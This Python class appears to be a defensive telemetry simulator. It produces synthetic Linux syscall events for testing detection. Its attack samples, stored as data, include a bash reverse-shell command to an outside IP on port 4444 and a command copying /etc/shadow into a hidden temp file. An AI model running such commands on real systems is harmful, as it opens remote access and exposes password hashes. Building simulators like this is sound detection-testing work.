import random
from datetime import datetime
from typing import Dict, Any, List

class LinuxSyscallMonitor:
    """
    Linux eBPF & auditd telemetry collector simulation.
    Captures process spawns (`execve`), network socket connects, and file accesses.
    When `simulate_attacks=True`, injects Linux attack sequences (T1059.004 unauthorized bash spawn, /etc/shadow access).
    """
    def __init__(self, simulate_attacks: bool = False):
        self.simulate_attacks = simulate_attacks
        self.benign_processes = [
            {"proc": "sshd", "cmd": "/usr/sbin/sshd -D", "port": 22},
            {"proc": "nginx", "cmd": "nginx: worker process", "port": 80},
            {"proc": "python3", "cmd": "python3 main.py", "port": 8000},
            {"proc": "systemd", "cmd": "/sbin/init", "port": 0},
            {"proc": "cron", "cmd": "/usr/sbin/cron -f", "port": 0}
        ]
        self.attack_patterns = [
            {
                "event_type": "PROCESS_SPAWN",
                "severity_level": 4,
                "process_name": "bash",
                "process_id": random.randint(3000, 9000),
                "command_line": "/bin/bash -i >& /dev/tcp/185.220.101.4/4444 0>&1",
                "destination_ip": "185.220.101.4",
                "destination_port": 4444,
                "file_hash": "a9f83c1b2e8d4a7b0c9f8e7d6a5b4c3e2f1a0b9c",
                "mitre_tactic": "Execution",
                "mitre_technique": "T1059",
                "raw_payload": {"syscall": "execve", "euid": 0, "path": "/bin/bash"}
            },
            {
                "event_type": "FILE_MODIFY",
                "severity_level": 5,
                "process_name": "cat",
                "process_id": random.randint(3000, 9000),
                "command_line": "cat /etc/shadow > /tmp/.creds.txt",
                "file_hash": "b2e1c9d8a7f6e5b4c3d2a1f0e9d8c7b6a5f4e3d2",
                "mitre_tactic": "Credential Access",
                "mitre_technique": "T1003",
                "raw_payload": {"syscall": "openat", "target": "/etc/shadow", "flags": "O_RDONLY"}
            }
        ]

    def collect(self) -> List[Dict[str, Any]]:
        events = []
        # Generate 1-3 benign normal system events
        for _ in range(random.randint(1, 3)):
            bp = random.choice(self.benign_processes)
            events.append({
                "event_type": "NETWORK_CONNECT" if bp["port"] > 0 else "PROCESS_SPAWN",
                "severity_level": 1,
                "process_name": bp["proc"],
                "process_id": random.randint(100, 2000),
                "command_line": bp["cmd"],
                "destination_ip": "10.0.1.15" if bp["port"] > 0 else None,
                "destination_port": bp["port"] if bp["port"] > 0 else None,
                "file_hash": "c1f8e2d4a9b7c8e6f5a4b3c2d1e0f9a8b7c6d5e4",
                "mitre_tactic": None,
                "mitre_technique": None,
                "raw_payload": {"os": "Linux", "collector": "eBPF"}
            })

        # Occasional synthetic attack sequence if attack simulation enabled
        if self.simulate_attacks and random.random() < 0.25:
            events.append(random.choice(self.attack_patterns))

        return events
